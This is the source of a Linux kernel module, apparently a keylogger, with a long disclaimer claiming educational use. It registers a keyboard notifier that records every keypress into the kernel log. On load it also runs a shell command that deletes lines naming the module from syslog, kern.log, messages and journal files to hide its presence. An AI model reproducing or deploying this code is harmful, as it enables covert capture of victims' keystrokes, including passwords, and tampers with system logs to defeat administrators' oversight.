/*
 * ============================================================================
 * DISCLAIMER
 * ============================================================================
 *
 * 1. Educational and Demonstrative Use Only
 *    This code is provided strictly for educational, research, and demonstration
 *    purposes. It is NOT intended for deployment in production environments or
 *    for any unauthorized, malicious, or illegal activities. You must obtain
 *    explicit permission before running or testing it on any system.
 *
 * 2. No Warranty
 *    THIS SOFTWARE IS PROVIDED “AS IS,” WITHOUT ANY EXPRESS OR IMPLIED WARRANTY.
 *    TO THE FULLEST EXTENT PERMITTED BY APPLICABLE LAW, THE AUTHOR DISCLAIMS
 *    ALL WARRANTIES, INCLUDING BUT NOT LIMITED TO MERCHANTABILITY, FITNESS FOR
 *    A PARTICULAR PURPOSE, AND NON-INFRINGEMENT. NO WARRANTY SHALL ARISE FROM
 *    COURSE OF DEALING OR USAGE.
 *
 * 3. Limitation of Liability
 *    UNDER NO CIRCUMSTANCES SHALL THE AUTHOR OR CONTRIBUTORS BE LIABLE FOR
 *    ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL, EXEMPLARY, OR CONSEQUENTIAL
 *    DAMAGES, INCLUDING BUT NOT LIMITED TO:
 *      - LOSS OF PROFITS
 *      - LOSS OF DATA
 *      - INTERRUPTION OF BUSINESS
 *      - SYSTEM FAILURE OR MALFUNCTION
 *      - ANY OTHER DAMAGES WHATSOEVER
 *    EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGES.
 *
 * 4. Assumption of Risk
 *    You assume full responsibility for any risk associated with compiling,
 *    modifying, or executing this code. Kernel-level modifications can
 *    destabilize or corrupt an operating system, compromise data integrity,
 *    and expose systems to security vulnerabilities. Any harm to hardware,
 *    software, data, or third-party systems is solely your responsibility.
 *
 * 5. Compliance with Laws
 *    You are solely responsible for ensuring that your use of this code
 *    complies with all applicable local, national, and international laws.
 *    The author does not condone or support any illegal or unethical activities.
 *    Consult a qualified attorney if you are uncertain about the legal
 *    implications of using or testing this software.
 *
 * 6. No Endorsement
 *    References to third-party libraries, techniques, or resources within
 *    this project do not imply endorsement by the author. You bear all
 *    consequences of incorporating or distributing external components.
 *
 * 7. Amendments and Updates
 *    The author reserves the right to modify, update, or revoke this
 *    disclaimer at any time without prior notice. It is your responsibility
 *    to review this notice periodically and comply with any changes.
 *
 * 8. Governing Law
 *    This disclaimer and your use of this software shall be governed by and
 *    construed in accordance with the laws of the jurisdiction in which you
 *    reside, without regard to its conflict-of-law principles.
 *
 * ============================================================================
 * By including, compiling, or executing any portion of this code, you
 * acknowledge that you have read, understood, and agreed to all terms of
 * this disclaimer.
 * ============================================================================
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/syscalls.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/version.h>
#include <linux/kmod.h>
#include <linux/keyboard.h>
#include <linux/notifier.h>
#include <linux/input.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Ethical Hacker");
MODULE_DESCRIPTION("Educational purposes inv3rz.ko");

static struct notifier_block teclado_nb;

// Mapa básico de teclas comunes
static const char *key_names[256] = {
    [KEY_A] = "A", [KEY_B] = "B", [KEY_C] = "C", [KEY_D] = "D",
    [KEY_E] = "E", [KEY_F] = "F", [KEY_G] = "G", [KEY_H] = "H",
    [KEY_I] = "I", [KEY_J] = "J", [KEY_K] = "K", [KEY_L] = "L",
    [KEY_M] = "M", [KEY_N] = "N", [KEY_O] = "O", [KEY_P] = "P",
    [KEY_Q] = "Q", [KEY_R] = "R", [KEY_S] = "S", [KEY_T] = "T",
    [KEY_U] = "U", [KEY_V] = "V", [KEY_W] = "W", [KEY_X] = "X",
    [KEY_Y] = "Y", [KEY_Z] = "Z",
    [KEY_1] = "1", [KEY_2] = "2", [KEY_3] = "3", [KEY_4] = "4",
    [KEY_5] = "5", [KEY_6] = "6", [KEY_7] = "7", [KEY_8] = "8",
    [KEY_9] = "9", [KEY_0] = "0",
    [KEY_ENTER] = "ENTER", [KEY_ESC] = "ESC", [KEY_BACKSPACE] = "BACKSPACE",
    [KEY_TAB] = "TAB", [KEY_SPACE] = "SPACE", [KEY_LEFTSHIFT] = "SHIFT",
    [KEY_RIGHTSHIFT] = "SHIFT", [KEY_LEFTCTRL] = "CTRL", [KEY_RIGHTCTRL] = "CTRL",
    [KEY_LEFTALT] = "ALT", [KEY_RIGHTALT] = "ALT", [KEY_CAPSLOCK] = "CAPSLOCK"
};

static int teclado_evento(struct notifier_block *nblock, unsigned long code, void *_param) {
    struct keyboard_notifier_param *param = _param;

    if (code == KBD_KEYCODE && param->down) {
        if (param->value < 256 && key_names[param->value]) {
            printk(KERN_INFO "Tecla presionada: %s\n", key_names[param->value]);
        } else {
            printk(KERN_INFO "Tecla presionada: código %u\n", param->value);
        }
    }

    return NOTIFY_OK;
}


static int __init inv3rz_loader(void) {
    int ret;

    // Limpieza de logs
    static char *envp[] = {
        "HOME=/",
        "TERM=linux",
        "PATH=/sbin:/bin:/usr/sbin:/usr/bin",
        NULL
    };

    static char *argv[] = {
        "/bin/sh", "-c",
        "MODULENAME='inv3rz.ko'; "
        "for LOGFILE in /var/log/syslog /var/log/kern.log /var/log/messages /var/log/journal/*/system.journal; do "
        "[ -f \"$LOGFILE\" ] && sed -i \"/$MODULENAME/d\" \"$LOGFILE\"; "
        "done",
        NULL
    };

    ret = call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);

    // Registro de teclado
    teclado_nb.notifier_call = teclado_evento;
    register_keyboard_notifier(&teclado_nb);

    return 0;
}

static void __exit inv3rz_disabler(void) {
    unregister_keyboard_notifier(&teclado_nb);
}

module_init(inv3rz_loader);
module_exit(inv3rz_disabler);


